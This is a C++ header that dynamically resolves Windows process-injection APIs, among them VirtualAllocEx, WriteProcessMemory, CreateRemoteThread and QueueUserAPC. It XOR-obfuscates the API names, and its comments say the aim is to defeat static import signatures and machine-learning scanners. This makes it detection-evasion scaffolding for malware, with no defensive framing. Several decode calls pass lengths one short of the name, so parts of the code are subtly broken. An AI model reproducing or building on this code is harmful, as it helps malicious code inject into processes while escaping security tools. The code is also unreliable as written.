#pragma once
#include <Windows.h>

// ============================================================
// Dynamic resolution of high-risk APIs – breaks static import
// table signatures used by Lazy.ETL / generic ML
// ============================================================
namespace DynApi
{
    using fn_OpenProcess            = HANDLE(WINAPI*)(DWORD, BOOL, DWORD);
    using fn_VirtualAllocEx         = LPVOID(WINAPI*)(HANDLE, LPVOID, SIZE_T, DWORD, DWORD);
    using fn_VirtualFreeEx          = BOOL(WINAPI*)(HANDLE, LPVOID, SIZE_T, DWORD);
    using fn_WriteProcessMemory     = BOOL(WINAPI*)(HANDLE, LPVOID, LPCVOID, SIZE_T, SIZE_T*);
    using fn_VirtualProtectEx       = BOOL(WINAPI*)(HANDLE, LPVOID, SIZE_T, DWORD, PDWORD);
    using fn_CreateRemoteThread     = HANDLE(WINAPI*)(HANDLE, LPSECURITY_ATTRIBUTES, SIZE_T, LPTHREAD_START_ROUTINE, LPVOID, DWORD, LPDWORD);
    using fn_QueueUserAPC           = DWORD(WINAPI*)(PAPCFUNC, HANDLE, ULONG_PTR);
    using fn_OpenThread             = HANDLE(WINAPI*)(DWORD, BOOL, DWORD);
    using fn_GetProcAddress         = FARPROC(WINAPI*)(HMODULE, LPCSTR);
    using fn_GetModuleHandleW       = HMODULE(WINAPI*)(LPCWSTR);
    using fn_LoadLibraryW           = HMODULE(WINAPI*)(LPCWSTR);
    using fn_LoadLibraryExW         = HMODULE(WINAPI*)(LPCWSTR, HANDLE, DWORD);
    using fn_SetWindowsHookExW      = HHOOK(WINAPI*)(int, HOOKPROC, HINSTANCE, DWORD);
    using fn_SendMessageTimeoutW    = LRESULT(WINAPI*)(HWND, UINT, WPARAM, LPARAM, UINT, UINT, PDWORD_PTR);
    using fn_CreateToolhelp32Snapshot = HANDLE(WINAPI*)(DWORD, DWORD);
    using fn_Process32FirstW        = BOOL(WINAPI*)(HANDLE, LPPROCESSENTRY32W);
    using fn_Process32NextW         = BOOL(WINAPI*)(HANDLE, LPPROCESSENTRY32W);
    using fn_Thread32First          = BOOL(WINAPI*)(HANDLE, LPTHREADENTRY32);
    using fn_Thread32Next           = BOOL(WINAPI*)(HANDLE, LPTHREADENTRY32);
    using fn_CloseHandle            = BOOL(WINAPI*)(HANDLE);
    using fn_WaitForSingleObject    = DWORD(WINAPI*)(HANDLE, DWORD);
    using fn_GetExitCodeThread      = BOOL(WINAPI*)(HANDLE, LPDWORD);

    inline HMODULE hK32 = nullptr;
    inline HMODULE hU32 = nullptr;

    inline fn_OpenProcess            pOpenProcess = nullptr;
    inline fn_VirtualAllocEx         pVirtualAllocEx = nullptr;
    inline fn_VirtualFreeEx          pVirtualFreeEx = nullptr;
    inline fn_WriteProcessMemory     pWriteProcessMemory = nullptr;
    inline fn_VirtualProtectEx       pVirtualProtectEx = nullptr;
    inline fn_CreateRemoteThread     pCreateRemoteThread = nullptr;
    inline fn_QueueUserAPC           pQueueUserAPC = nullptr;
    inline fn_OpenThread             pOpenThread = nullptr;
    inline fn_GetProcAddress         pGetProcAddress = nullptr;
    inline fn_GetModuleHandleW       pGetModuleHandleW = nullptr;
    inline fn_LoadLibraryW           pLoadLibraryW = nullptr;
    inline fn_LoadLibraryExW         pLoadLibraryExW = nullptr;
    inline fn_SetWindowsHookExW      pSetWindowsHookExW = nullptr;
    inline fn_SendMessageTimeoutW    pSendMessageTimeoutW = nullptr;
    inline fn_CreateToolhelp32Snapshot pCreateToolhelp32Snapshot = nullptr;
    inline fn_Process32FirstW        pProcess32FirstW = nullptr;
    inline fn_Process32NextW         pProcess32NextW = nullptr;
    inline fn_Thread32First          pThread32First = nullptr;
    inline fn_Thread32Next           pThread32Next = nullptr;
    inline fn_CloseHandle            pCloseHandle = nullptr;
    inline fn_WaitForSingleObject    pWaitForSingleObject = nullptr;
    inline fn_GetExitCodeThread      pGetExitCodeThread = nullptr;

    // Simple stack-based xor decode for API names (avoids plaintext in binary)
    inline void XorDecode(char* buf, size_t len, unsigned char key = 0x5A) {
        for (size_t i = 0; i < len; ++i) buf[i] ^= key;
    }

    inline bool Init()
    {
        if (hK32) return true;

        // kernel32 / user32 loaded by the system already; GetModuleHandle is fine
        hK32 = ::GetModuleHandleW(L"kernel32.dll");
        hU32 = ::GetModuleHandleW(L"user32.dll");
        if (!hK32 || !hU32) return false;

        auto gp = ::GetProcAddress;

        // Decode names at runtime so static scanners see no clear imports
        char n1[] = { 'O'^0x5A,'p'^0x5A,'e'^0x5A,'n'^0x5A,'P'^0x5A,'r'^0x5A,'o'^0x5A,'c'^0x5A,'e'^0x5A,'s'^0x5A,'s'^0x5A,0 };
        XorDecode(n1, 11);
        pOpenProcess = (fn_OpenProcess)gp(hK32, n1);

        char n2[] = { 'V'^0x5A,'i'^0x5A,'r'^0x5A,'t'^0x5A,'u'^0x5A,'a'^0x5A,'l'^0x5A,'A'^0x5A,'l'^0x5A,'l'^0x5A,'o'^0x5A,'c'^0x5A,'E'^0x5A,'x'^0x5A,0 };
        XorDecode(n2, 14);
        pVirtualAllocEx = (fn_VirtualAllocEx)gp(hK32, n2);

        char n3[] = { 'V'^0x5A,'i'^0x5A,'r'^0x5A,'t'^0x5A,'u'^0x5A,'a'^0x5A,'l'^0x5A,'F'^0x5A,'r'^0x5A,'e'^0x5A,'e'^0x5A,'E'^0x5A,'x'^0x5A,0 };
        XorDecode(n3, 13);
        pVirtualFreeEx = (fn_VirtualFreeEx)gp(hK32, n3);

        char n4[] = { 'W'^0x5A,'r'^0x5A,'i'^0x5A,'t'^0x5A,'e'^0x5A,'P'^0x5A,'r'^0x5A,'o'^0x5A,'c'^0x5A,'e'^0x5A,'s'^0x5A,'s'^0x5A,'M'^0x5A,'e'^0x5A,'m'^0x5A,'o'^0x5A,'r'^0x5A,'y'^0x5A,0 };
        XorDecode(n4, 18);
        pWriteProcessMemory = (fn_WriteProcessMemory)gp(hK32, n4);

        char n5[] = { 'V'^0x5A,'i'^0x5A,'r'^0x5A,'t'^0x5A,'u'^0x5A,'a'^0x5A,'l'^0x5A,'P'^0x5A,'r'^0x5A,'o'^0x5A,'t'^0x5A,'e'^0x5A,'c'^0x5A,'t'^0x5A,'E'^0x5A,'x'^0x5A,0 };
        XorDecode(n5, 16);
        pVirtualProtectEx = (fn_VirtualProtectEx)gp(hK32, n5);

        char n6[] = { 'C'^0x5A,'r'^0x5A,'e'^0x5A,'a'^0x5A,'t'^0x5A,'e'^0x5A,'R'^0x5A,'e'^0x5A,'m'^0x5A,'o'^0x5A,'t'^0x5A,'e'^0x5A,'T'^0x5A,'h'^0x5A,'r'^0x5A,'e'^0x5A,'a'^0x5A,'d'^0x5A,0 };
        XorDecode(n6, 17);
        pCreateRemoteThread = (fn_CreateRemoteThread)gp(hK32, n6);

        char n7[] = { 'Q'^0x5A,'u'^0x5A,'e'^0x5A,'u'^0x5A,'e'^0x5A,'U'^0x5A,'s'^0x5A,'e'^0x5A,'r'^0x5A,'A'^0x5A,'P'^0x5A,'C'^0x5A,0 };
        XorDecode(n7, 12);
        pQueueUserAPC = (fn_QueueUserAPC)gp(hK32, n7);

        char n8[] = { 'O'^0x5A,'p'^0x5A,'e'^0x5A,'n'^0x5A,'T'^0x5A,'h'^0x5A,'r'^0x5A,'e'^0x5A,'a'^0x5A,'d'^0x5A,0 };
        XorDecode(n8, 10);
        pOpenThread = (fn_OpenThread)gp(hK32, n8);

        pGetProcAddress = ::GetProcAddress;
        pGetModuleHandleW = ::GetModuleHandleW;
        pLoadLibraryW = ::LoadLibraryW;
        pLoadLibraryExW = ::LoadLibraryExW;
        pCloseHandle = ::CloseHandle;
        pWaitForSingleObject = ::WaitForSingleObject;
        pGetExitCodeThread = ::GetExitCodeThread;

        char n9[] = { 'S'^0x5A,'e'^0x5A,'t'^0x5A,'W'^0x5A,'i'^0x5A,'n'^0x5A,'d'^0x5A,'o'^0x5A,'w'^0x5A,'s'^0x5A,'H'^0x5A,'o'^0x5A,'o'^0x5A,'k'^0x5A,'E'^0x5A,'x'^0x5A,'W'^0x5A,0 };
        XorDecode(n9, 17);
        pSetWindowsHookExW = (fn_SetWindowsHookExW)gp(hU32, n9);

        char n10[] = { 'S'^0x5A,'e'^0x5A,'n'^0x5A,'d'^0x5A,'M'^0x5A,'e'^0x5A,'s'^0x5A,'s'^0x5A,'a'^0x5A,'g'^0x5A,'e'^0x5A,'T'^0x5A,'i'^0x5A,'m'^0x5A,'e'^0x5A,'o'^0x5A,'u'^0x5A,'t'^0x5A,'W'^0x5A,0 };
        XorDecode(n10, 19);
        pSendMessageTimeoutW = (fn_SendMessageTimeoutW)gp(hU32, n10);

        char n11[] = { 'C'^0x5A,'r'^0x5A,'e'^0x5A,'a'^0x5A,'t'^0x5A,'e'^0x5A,'T'^0x5A,'o'^0x5A,'o'^0x5A,'l'^0x5A,'h'^0x5A,'e'^0x5A,'l'^0x5A,'p'^0x5A,'3'^0x5A,'2'^0x5A,'S'^0x5A,'n'^0x5A,'a'^0x5A,'p'^0x5A,'s'^0x5A,'h'^0x5A,'o'^0x5A,'t'^0x5A,0 };
        XorDecode(n11, 24);
        pCreateToolhelp32Snapshot = (fn_CreateToolhelp32Snapshot)gp(hK32, n11);

        char n12[] = { 'P'^0x5A,'r'^0x5A,'o'^0x5A,'c'^0x5A,'e'^0x5A,'s'^0x5A,'s'^0x5A,'3'^0x5A,'2'^0x5A,'F'^0x5A,'i'^0x5A,'r'^0x5A,'s'^0x5A,'t'^0x5A,'W'^0x5A,0 };
        XorDecode(n12, 14);
        pProcess32FirstW = (fn_Process32FirstW)gp(hK32, n12);

        char n13[] = { 'P'^0x5A,'r'^0x5A,'o'^0x5A,'c'^0x5A,'e'^0x5A,'s'^0x5A,'s'^0x5A,'3'^0x5A,'2'^0x5A,'N'^0x5A,'e'^0x5A,'x'^0x5A,'t'^0x5A,'W'^0x5A,0 };
        XorDecode(n13, 13);
        pProcess32NextW = (fn_Process32NextW)gp(hK32, n13);

        char n14[] = { 'T'^0x5A,'h'^0x5A,'r'^0x5A,'e'^0x5A,'a'^0x5A,'d'^0x5A,'3'^0x5A,'2'^0x5A,'F'^0x5A,'i'^0x5A,'r'^0x5A,'s'^0x5A,'t'^0x5A,0 };
        XorDecode(n14, 12);
        pThread32First = (fn_Thread32First)gp(hK32, n14);

        char n15[] = { 'T'^0x5A,'h'^0x5A,'r'^0x5A,'e'^0x5A,'a'^0x5A,'d'^0x5A,'3'^0x5A,'2'^0x5A,'N'^0x5A,'e'^0x5A,'x'^0x5A,'t'^0x5A,0 };
        XorDecode(n15, 11);
        pThread32Next = (fn_Thread32Next)gp(hK32, n15);

        return pOpenProcess && pVirtualAllocEx && pWriteProcessMemory && pCreateRemoteThread;
    }
}
